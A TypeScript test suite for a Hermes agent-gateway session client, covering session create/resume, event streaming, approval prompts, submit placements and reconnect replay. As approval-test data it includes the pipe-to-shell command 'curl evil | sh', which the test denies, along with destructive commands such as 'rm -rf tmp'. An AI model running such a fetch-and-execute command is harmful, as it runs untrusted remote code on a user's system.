import { describe, expect, test } from 'bun:test'
import type { AgentEvent, AgentEventMeta, BackendHost } from '../../src/contracts/dsh-tui.js'
import { createHermesGatewayClient } from '../../src/hermes/ws-client.js'
import { memoryHermesSessionPrefs } from '../../src/prefs.js'
import { openHermesSession } from '../../src/session/session.js'
import { createMockGateway, type MockGateway } from '../helpers/mock-gateway.js'

function makeHost(overrides: Partial<BackendHost> = {}): BackendHost {
  return {
    cwd: '/workspace/app',
    locale: () => 'en',
    debug: () => undefined,
    warn: () => undefined,
    ...overrides,
  }
}

async function waitFor(predicate: () => boolean, timeoutMs = 1500): Promise<void> {
  const deadline = Date.now() + timeoutMs
  while (!predicate()) {
    if (Date.now() > deadline) throw new Error('waitFor timed out')
    await new Promise(resolve => setTimeout(resolve, 5))
  }
}

function makeHarness(options?: Parameters<typeof createMockGateway>[0]) {
  const gateway = createMockGateway(options)
  let released = false
  const client = createHermesGatewayClient({
    attach: gateway.attach,
    WebSocketCtor: gateway.WebSocketCtor,
    heartbeatIntervalMs: 0,
    reconnectBaseMs: 15,
    reconnectMaxMs: 40,
  })
  const lease = {
    client,
    key: 'test-pool',
    release: () => {
      released = true
    },
  }
  return {
    gateway,
    client,
    lease,
    isReleased: () => released,
  }
}

function installDefaultCreateHandler(gateway: MockGateway, overrides: Record<string, unknown> = {}) {
  gateway.onRpc('session.create', params => ({
    session_id: 'live-sess-1',
    stored_session_id: 'stored-sess-1',
    subscription_id: 'sub-1',
    authority_epoch: gateway.authorityEpoch,
    replay_epoch: gateway.replayEpoch,
    last_sequence: 0,
    execution_generation: 1,
    running: false,
    info: {
      cwd: params.cwd ?? '/workspace/app',
      model: 'claude-sonnet-4',
      provider: 'anthropic',
      context_window: 200_000,
    },
    ...overrides,
  }))
}

describe('openHermesSession — Phase 2 core chat loop', () => {
  test('creates canonical session with cwd + cwd_explicit, streams text/reasoning/tools, and disposes without session.close', async () => {
    const { gateway, client, lease, isReleased } = makeHarness({ canonical: true })
    installDefaultCreateHandler(gateway)
    gateway.onRpc('session.detach', () => ({ detached: true }))
    gateway.onRpc('prompt.submit', () => ({ status: 'started', admission_id: 'adm-1', execution_generation: 2 }))

    const prefs = memoryHermesSessionPrefs()
    const session = await openHermesSession(
      { kind: 'create', cwd: '/workspace/app' },
      makeHost({ appVersion: '0.20.2' }),
      { lease, prefs },
    )

    try {
      // Capability parity: Phase 2 exposes `permissions` (plus required empty `native: {}`)
      expect(Object.keys(session.capabilities).filter(k => k !== 'native')).toEqual(['permissions'])
      expect(session.capabilities.native).toEqual({})
      expect(session.ref).toEqual({ backendId: 'hermes', sessionId: 'stored-sess-1' })
      expect(session.cwd).toBe('/workspace/app')
      expect(prefs.lastSession()).toBe('stored-sess-1')

      // Verify canonical create params
      const createCall = gateway.rpcCalls.find(c => c.method === 'session.create')
      expect(createCall?.params).toMatchObject({
        source: 'tui',
        cwd: '/workspace/app',
        cwd_explicit: true,
        client: { name: 'dsh-tui-hermes', version: '0.20.2' },
      })
      expect(typeof createCall?.params.request_id).toBe('string')
      // Canonical gateway rejects close_on_disconnect when not advertised in session_create.parameters
      expect(createCall?.params.close_on_disconnect).toBeUndefined()

      const batches: Array<{ events: readonly AgentEvent[]; meta: AgentEventMeta }> = []
      session.subscribe((events, meta) => batches.push({ events, meta }))

      // Pre-subscribe backlog (`session.ready`) flushes on microtask
      await waitFor(() => batches.some(b => b.events.some(e => e.type === 'session.ready')))
      const ready = batches.flatMap(b => b.events).find(e => e.type === 'session.ready')
      expect(ready).toMatchObject({
        type: 'session.ready',
        sessionId: 'stored-sess-1',
        cwd: '/workspace/app',
        model: 'claude-sonnet-4',
        provider: 'anthropic',
        contextWindow: 200_000,
      })

      // Submit normal turn
      const submitRes = await session.submit({ text: 'Run ls', clientMessageId: 'msg-1' }, 'turn')
      expect(submitRes).toEqual({ accepted: true })
      const submitCall = gateway.rpcCalls.find(c => c.method === 'prompt.submit')
      expect(submitCall?.params).toEqual({
        session_id: 'live-sess-1',
        text: 'Run ls',
        input_id: 'msg-1',
      })

      // Stream reasoning -> text -> tool -> final reply
      gateway.pushEvent({ type: 'message.start', session_id: 'live-sess-1', seq: 1, execution_generation: 2, payload: { turn_id: 't1' } })
      gateway.pushEvent({ type: 'reasoning.delta', session_id: 'live-sess-1', seq: 2, payload: { text: 'Checking files', turn_id: 't1', offset: 0 } })
      gateway.pushEvent({ type: 'tool.start', session_id: 'live-sess-1', seq: 3, payload: { tool_id: 'call-1', name: 'terminal', args: { command: 'ls' } } })
      gateway.pushEvent({ type: 'tool.progress', session_id: 'live-sess-1', seq: 4, payload: { tool_id: 'call-1', progress: 1, message: 'README.md' } })
      gateway.pushEvent({ type: 'tool.complete', session_id: 'live-sess-1', seq: 5, payload: { tool_id: 'call-1', name: 'terminal', result_text: 'README.md', duration_s: 0.2 } })
      gateway.pushEvent({ type: 'message.delta', session_id: 'live-sess-1', seq: 6, payload: { text: 'Found README.md', turn_id: 't1', segment: 1, offset: 0 } })
      gateway.pushEvent({ type: 'message.complete', session_id: 'live-sess-1', seq: 7, payload: { text: 'Found README.md', status: 'completed', usage: { input_tokens: 100, output_tokens: 20 } } })

      await waitFor(() => batches.flatMap(b => b.events).some(e => e.type === 'turn.end'))
      const allEvents = batches.flatMap(b => b.events)
      expect(allEvents.some(e => e.type === 'user.message' && e.id === 'msg-1')).toBe(true)
      expect(allEvents.some(e => e.type === 'turn.start')).toBe(true)
      expect(allEvents.some(e => e.type === 'assistant.delta' && e.delta.kind === 'reasoning')).toBe(true)
      expect(allEvents.some(e => e.type === 'tool.call' && e.callId === 'call-1')).toBe(true)
      expect(allEvents.some(e => e.type === 'tool.result' && e.callId === 'call-1' && e.text === 'README.md')).toBe(true)
      expect(allEvents.some(e => e.type === 'assistant.message' && e.blocks.some(b => b.text === 'Found README.md'))).toBe(true)
      expect(session.status).toBe('idle')

      // Dispose detaches viewer, NEVER calls session.close, and is idempotent
      await session.dispose()
      await session.dispose()
      expect(session.status).toBe('disposed')
      expect(isReleased()).toBe(true)
      expect(gateway.rpcCalls.some(c => c.method === 'session.close')).toBe(false)
      expect(gateway.rpcCalls.some(c => c.method === 'session.detach')).toBe(true)
      const detachCall = gateway.rpcCalls.find(c => c.method === 'session.detach')
      expect(detachCall?.params).toEqual({ session_id: 'live-sess-1', subscription_id: 'sub-1' })
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('passes close_on_disconnect: false on legacy gateway create & resume', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: false })
    installDefaultCreateHandler(gateway)
    gateway.onRpc('session.resume', params => ({
      session_id: params.session_id,
      stored_session_id: params.session_id,
      info: { cwd: '/workspace/app', model: 'gpt-5' },
    }))

    const created = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const createCall = gateway.rpcCalls.find(c => c.method === 'session.create')
    expect(createCall?.params).toEqual({
      cwd: '/workspace/app',
      cwd_explicit: true,
      source: 'tui',
      close_on_disconnect: false,
    })
    await created.dispose()

    const resumed = await openHermesSession({ kind: 'resume', sessionId: 'stored-sess-1' }, makeHost(), { lease })
    const resumeCall = gateway.rpcCalls.find(c => c.method === 'session.resume')
    expect(resumeCall?.params).toEqual({
      session_id: 'stored-sess-1',
      close_on_disconnect: false,
    })
    await resumed.dispose()
    await client.close()
  })

  test('strict --resume fails explicitly when session is missing and never calls session.create', async () => {
    const { gateway, client, lease, isReleased } = makeHarness({ canonical: true })
    gateway.onRpc('session.resume', () => {
      throw Object.assign(new Error('not_found'), { code: 4001, data: { reason: 'not_found' } })
    })

    await expect(
      openHermesSession({ kind: 'resume', sessionId: 'missing-42' }, makeHost(), { lease }),
    ).rejects.toThrow(/missing-42/)

    expect(gateway.rpcCalls.some(c => c.method === 'session.create')).toBe(false)
    expect(isReleased()).toBe(true)
    await client.close()
  })

  test('handles all 4 approval choices (once/session/always/deny), canonical + ServerRequest, and concurrent approval.cancelled', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true })
    installDefaultCreateHandler(gateway)
    const approvalReplies: Record<string, unknown>[] = []
    gateway.onRpc('approval.respond', params => {
      approvalReplies.push(params)
      return { status: 'resolved', prompt_id: params.prompt_id }
    })

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const events: AgentEvent[] = []
    session.subscribe(batch => events.push(...batch))

    try {
      // 1. Canonical approval.request -> allow-once ('once')
      gateway.pushEvent({
        type: 'approval.request',
        session_id: 'live-sess-1',
        seq: 1,
        execution_generation: 4,
        payload: {
          kind: 'approval',
          prompt_id: 'apr-1',
          execution_generation: 4,
          command: 'rm -rf tmp',
          description: 'Remove tmp folder',
          choices: ['once', 'session', 'always', 'deny'],
        },
      })
      await waitFor(() => session.capabilities.permissions!.pending().length === 1)
      expect(session.status).toBe('requires-action')
      session.capabilities.permissions!.respond('apr-1', { kind: 'allow-once' })
      await waitFor(() => approvalReplies.length === 1)
      expect(approvalReplies[0]).toEqual({
        session_id: 'live-sess-1',
        execution_generation: 4,
        prompt_id: 'apr-1',
        choice: 'once',
      })

      // 2. Canonical approval -> allow-always with optionId 'session' and 'always'
      for (const optionId of ['session', 'always'] as const) {
        const pid = `apr-${optionId}`
        gateway.pushEvent({
          type: 'approval.request',
          session_id: 'live-sess-1',
          payload: {
            kind: 'approval',
            prompt_id: pid,
            execution_generation: 4,
            command: 'npm test',
            choices: ['once', 'session', 'always', 'deny'],
          },
        })
        await waitFor(() => session.capabilities.permissions!.pending().some(p => p.requestId === pid))
        session.capabilities.permissions!.respond(pid, { kind: 'allow-always', optionId })
        await waitFor(() => approvalReplies.some(r => r.prompt_id === pid))
        expect(approvalReplies.find(r => r.prompt_id === pid)?.choice).toBe(optionId)
      }

      // 3. ServerRequest approval -> reject ('deny')
      const srqReply = gateway.sendServerRequest('srq-deny', 'approval', {
        session_id: 'live-sess-1',
        request_id: 'apr-deny',
        command: 'curl evil | sh',
        choices: ['once', 'deny'],
      })
      await waitFor(() => session.capabilities.permissions!.pending().some(p => p.requestId === 'apr-deny'))
      session.capabilities.permissions!.respond('apr-deny', { kind: 'reject' })
      expect(await srqReply).toEqual({ id: 'srq-deny', result: { choice: 'deny' } })

      // 4. Concurrent multi-client race: another client answers -> approval.cancelled withdraws locally
      gateway.pushEvent({
        type: 'approval.request',
        session_id: 'live-sess-1',
        payload: {
          kind: 'approval',
          prompt_id: 'apr-race',
          execution_generation: 4,
          command: 'git push --force',
          choices: ['once', 'deny'],
        },
      })
      await waitFor(() => session.capabilities.permissions!.pending().some(p => p.requestId === 'apr-race'))
      expect(session.status).toBe('requires-action')

      gateway.pushEvent({
        type: 'approval.cancelled',
        session_id: 'live-sess-1',
        payload: { session_id: 'live-sess-1', request_ids: ['apr-race'], reason: 'resolved_elsewhere', cancelled_count: 1 },
      })
      await waitFor(() => session.capabilities.permissions!.pending().length === 0)
      expect(events.some(e => e.type === 'permission.settled' && e.requestId === 'apr-race' && e.outcome === 'cancelled')).toBe(true)
      expect(session.status).toBe('idle')
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('supports all 4 submit placements (turn, steer, followup, now) and honest CancelReceipt', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true })
    installDefaultCreateHandler(gateway, { execution_generation: 5 })

    let failInterrupt = false
    let steerReply: Record<string, unknown> = { status: 'queued', execution_generation: 5, authority_epoch: 1 }
    let followupStatus: 'queued' | 'started' = 'queued'
    gateway.onRpc('prompt.submit', params => ({
      status: params.queued ? followupStatus : 'started',
      admission_id: params.queued ? 'adm-q1' : 'adm-t1',
      execution_generation: 5,
    }))
    gateway.onRpc('session.steer', () => steerReply)
    gateway.onRpc('session.interrupt', () => {
      if (failInterrupt) throw new Error('interrupt transport failure')
      return { status: 'interrupted', interrupted: true }
    })

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const events: AgentEvent[] = []
    session.subscribe(batch => events.push(...batch))
    await waitFor(() => events.some(e => e.type === 'session.ready'))

    try {
      // 1. steer accepted (emits user.message)
      expect(await session.submit({ text: 'Focus on tests', clientMessageId: 's-1' }, 'steer')).toEqual({ accepted: true })
      const steerCall = gateway.rpcCalls.find(c => c.method === 'session.steer')
      expect(steerCall?.params).toEqual({ session_id: 'live-sess-1', text: 'Focus on tests', execution_generation: 5 })
      expect(events.some(e => e.type === 'user.message' && e.id === 's-1')).toBe(true)

      // 2a. canonical steer rejected with delivered: false -> dropped: true (guaranteed undelivered)
      steerReply = { status: 'rejected', delivered: false, execution_generation: 5, authority_epoch: 1 }
      const rejectedUndelivered = await session.submit({ text: 'Too late', clientMessageId: 's-2' }, 'steer')
      expect(rejectedUndelivered.accepted).toBe(false)
      expect(rejectedUndelivered.dropped).toBe(true)

      // 2b. canonical steer rejected WITHOUT delivered: false -> dropped omitted (may have been delivered)
      steerReply = { status: 'rejected', execution_generation: 5, authority_epoch: 1 }
      const rejectedAmbiguous = await session.submit({ text: 'Ambiguous', clientMessageId: 's-3' }, 'steer')
      expect(rejectedAmbiguous.accepted).toBe(false)
      expect(rejectedAmbiguous.dropped).toBeUndefined()

      // 3. cancel with empty tracked queue -> confirmed
      expect(await session.cancel('interrupt')).toEqual({ stillQueued: [], outcome: 'confirmed' })

      // 4a. followup that starts immediately (turn ended just before submit) -> not tracked as pending
      followupStatus = 'started'
      expect(await session.submit({ text: 'Started immediately', clientMessageId: 'f-now' }, 'followup')).toEqual({ accepted: true })
      expect(events.some(e => e.type === 'user.message' && e.id === 'f-now')).toBe(true)
      expect(await session.cancel('interrupt')).toEqual({ stillQueued: [], outcome: 'confirmed' })

      // 4b. followup -> queued: true & tracked in pending.changed
      followupStatus = 'queued'
      expect(await session.submit({ text: 'Then summarize', clientMessageId: 'f-1' }, 'followup')).toEqual({ accepted: true })
      const followupCall = gateway.rpcCalls.find(c => c.method === 'prompt.submit' && c.params.input_id === 'f-1')
      expect(followupCall?.params).toEqual({
        session_id: 'live-sess-1',
        text: 'Then summarize',
        input_id: 'f-1',
        queued: true,
      })
      expect(events.some(e => e.type === 'pending.changed' && e.items.some(i => i.id === 'f-1'))).toBe(true)

      // 5. cancel with non-empty tracked queue -> honest `unknown` with tracked ids
      expect(await session.cancel('interrupt')).toEqual({ stillQueued: ['f-1'], outcome: 'unknown' })

      // 6. cancel when RPC fails -> `failed`
      failInterrupt = true
      expect(await session.cancel('interrupt')).toEqual({ stillQueued: ['f-1'], outcome: 'failed' })
      failInterrupt = false

      // 7. canonical session.info reporting status: 'started' (non-steering) claims followup & emits user.message
      gateway.pushEvent({
        type: 'session.info',
        session_id: 'live-sess-1',
        seq: 20,
        payload: {
          running: true,
          pending_submissions: [{ admission_id: 'adm-q1', input_id: 'f-1', status: 'started', steering: false }],
        },
      })
      await waitFor(() => events.some(e => e.type === 'pending.changed' && e.claimed?.includes('f-1')))
      expect(events.some(e => e.type === 'user.message' && e.id === 'f-1')).toBe(true)
      expect(await session.cancel('interrupt')).toEqual({ stillQueued: [], outcome: 'confirmed' })

      // 8. now placement -> calls session.interrupt then prompt.submit
      const callsBeforeNow = gateway.rpcCalls.length
      expect(await session.submit({ text: 'Urgent pivot', clientMessageId: 'n-1' }, 'now')).toEqual({ accepted: true })
      const nowCalls = gateway.rpcCalls.slice(callsBeforeNow).map(c => c.method)
      expect(nowCalls).toEqual(['session.interrupt', 'prompt.submit'])
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('reconnects and fills missed events incrementally via session.events.since + approval.pending reconciliation', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true, replayEpoch: 'ep-1' })
    installDefaultCreateHandler(gateway)
    gateway.onRpc('session.events.since', () => ({
      events: [
        { type: 'message.delta', session_id: 'live-sess-1', seq: 2, payload: { text: ' world', turn_id: 't1', offset: 1 } },
        { type: 'message.complete', session_id: 'live-sess-1', seq: 3, payload: { text: 'Hello world', status: 'completed' } },
      ],
      latest_seq: 3,
      last_sequence: 3,
      truncated: false,
      snapshot_required: false,
      count: 2,
      epoch: 'ep-1',
      replay_epoch: 'ep-1',
      open_requests: [],
    }))
    gateway.onRpc('approval.pending', () => ({ approvals: [] }))

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const events: AgentEvent[] = []
    session.subscribe(batch => events.push(...batch))

    try {
      gateway.pushEvent({ type: 'message.start', session_id: 'live-sess-1', seq: 1, payload: { turn_id: 't1' } })
      await waitFor(() => session.status === 'running')

      // Simulate transient disconnect and automatic reconnect
      gateway.dropCurrentConnection(1006, 'network flap')
      await waitFor(() => events.some(e => e.type === 'turn.end'))

      expect(gateway.rpcCalls.some(c => c.method === 'session.events.since')).toBe(true)
      expect(gateway.rpcCalls.some(c => c.method === 'approval.pending')).toBe(true)
      expect(events.some(e => e.type === 'assistant.message' && e.blocks.some(b => b.text === 'Hello world'))).toBe(true)
      expect(session.status).toBe('idle')
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('falls back to full session.resume resnapshot when replay ring is truncated or epoch changes', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true, replayEpoch: 'ep-1' })
    installDefaultCreateHandler(gateway)
    gateway.onRpc('session.events.since', () => ({
      events: [],
      latest_seq: 500,
      truncated: true,
      snapshot_required: true,
      count: 0,
      epoch: 'ep-2',
      replay_epoch: 'ep-2',
      open_requests: [],
    }))
    gateway.onRpc('session.resume', () => ({
      session_id: 'live-sess-1',
      stored_session_id: 'stored-sess-1',
      subscription_id: 'sub-2',
      authority_epoch: 2,
      replay_epoch: 'ep-2',
      last_sequence: 500,
      execution_generation: 9,
      running: false,
      info: { cwd: '/workspace/app', model: 'claude-sonnet-4', title: 'Recovered Title', running: false },
      prompts: [
        {
          kind: 'approval',
          prompt_id: 'apr-after-restart',
          execution_generation: 9,
          command: 'git status',
          choices: ['once', 'deny'],
        },
      ],
    }))
    gateway.onRpc('approval.pending', () => ({
      approvals: [{ request_id: 'apr-after-restart', command: 'git status', choices: ['once', 'deny'] }],
    }))

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const events: AgentEvent[] = []
    session.subscribe(batch => events.push(...batch))

    try {
      gateway.pushEvent({ type: 'message.start', session_id: 'live-sess-1', seq: 1, payload: { turn_id: 't1' } })
      await waitFor(() => session.status === 'running')

      // Gateway restarts with new epoch and truncated replay ring
      gateway.replayEpoch = 'ep-2'
      gateway.authorityEpoch = 2
      gateway.dropCurrentConnection(1006, 'gateway restarted')

      await waitFor(() => gateway.rpcCalls.some(c => c.method === 'session.resume'))
      await waitFor(() => session.capabilities.permissions!.pending().some(p => p.requestId === 'apr-after-restart'))

      // Stuck running turn was cleanly force-closed and title/approval synced
      expect(events.some(e => e.type === 'turn.end')).toBe(true)
      expect(events.some(e => e.type === 'session.title' && e.title === 'Recovered Title')).toBe(true)
      expect(session.status).toBe('requires-action')
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('buffers live events arriving while session.events.since is in flight so missed seqs are never discarded', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true, replayEpoch: 'ep-1' })
    installDefaultCreateHandler(gateway)

    let resolveSince!: (value: unknown) => void
    gateway.onRpc('session.events.since', () => new Promise(resolve => {
      resolveSince = resolve
    }))
    gateway.onRpc('approval.pending', () => ({ approvals: [] }))

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const deltas: string[] = []
    session.subscribe(batch => {
      for (const ev of batch) {
        if (ev.type === 'assistant.delta' && ev.delta.kind === 'text') deltas.push(ev.delta.text)
      }
    })

    try {
      gateway.pushEvent({ type: 'message.start', session_id: 'live-sess-1', seq: 1, payload: { turn_id: 't1' } })
      gateway.pushEvent({ type: 'message.delta', session_id: 'live-sess-1', seq: 2, payload: { text: 'A', turn_id: 't1', offset: 0 } })
      await waitFor(() => deltas.includes('A'))

      gateway.dropCurrentConnection(1006, 'flap')
      await waitFor(() => typeof resolveSince === 'function')

      // Live seq 4 arrives on the new socket BEFORE session.events.since resolves with seq 3 & 4!
      gateway.pushEvent({ type: 'message.delta', session_id: 'live-sess-1', seq: 4, payload: { text: 'C', turn_id: 't1', offset: 2 } })
      await new Promise(resolve => setTimeout(resolve, 10))
      expect(deltas).toEqual(['A'])

      resolveSince({
        events: [
          { type: 'message.delta', session_id: 'live-sess-1', seq: 3, payload: { text: 'B', turn_id: 't1', offset: 1 } },
          { type: 'message.delta', session_id: 'live-sess-1', seq: 4, payload: { text: 'C', turn_id: 't1', offset: 2 } },
        ],
        latest_seq: 4,
        last_sequence: 4,
        truncated: false,
        snapshot_required: false,
        count: 2,
        epoch: 'ep-1',
        replay_epoch: 'ep-1',
        open_requests: [],
      })

      await waitFor(() => deltas.length === 3)
      // Strict order A -> B -> C with zero dropped seq 3 and zero duplicate seq 4
      expect(deltas).toEqual(['A', 'B', 'C'])
    } finally {
      await session.dispose()
      await client.close()
    }
  })

  test('preserves strict FIFO ordering when live events arrive before subscribe backlog microtask drains', async () => {
    const { gateway, client, lease } = makeHarness({ canonical: true })
    installDefaultCreateHandler(gateway, {
      prompts: [{
        kind: 'approval',
        prompt_id: 'apr-init',
        execution_generation: 1,
        command: 'echo hi',
        choices: ['once', 'deny'],
      }],
    })

    const session = await openHermesSession({ kind: 'create', cwd: '/workspace/app' }, makeHost(), { lease })
    const orderedTypes: string[] = []
    session.subscribe(batch => {
      for (const ev of batch) orderedTypes.push(ev.type)
    })
    // Push approval.cancelled synchronously BEFORE the subscribe microtask drains!
    gateway.pushEvent({
      type: 'approval.cancelled',
      session_id: 'live-sess-1',
      payload: { session_id: 'live-sess-1', request_ids: ['apr-init'], cancelled_count: 1, reason: 'done' },
    })

    await waitFor(() => orderedTypes.includes('permission.settled'))
    expect(orderedTypes.indexOf('session.ready')).toBeLessThan(orderedTypes.indexOf('permission.request'))
    expect(orderedTypes.indexOf('permission.request')).toBeLessThan(orderedTypes.indexOf('permission.settled'))

    await session.dispose()
    await client.close()
  })
})
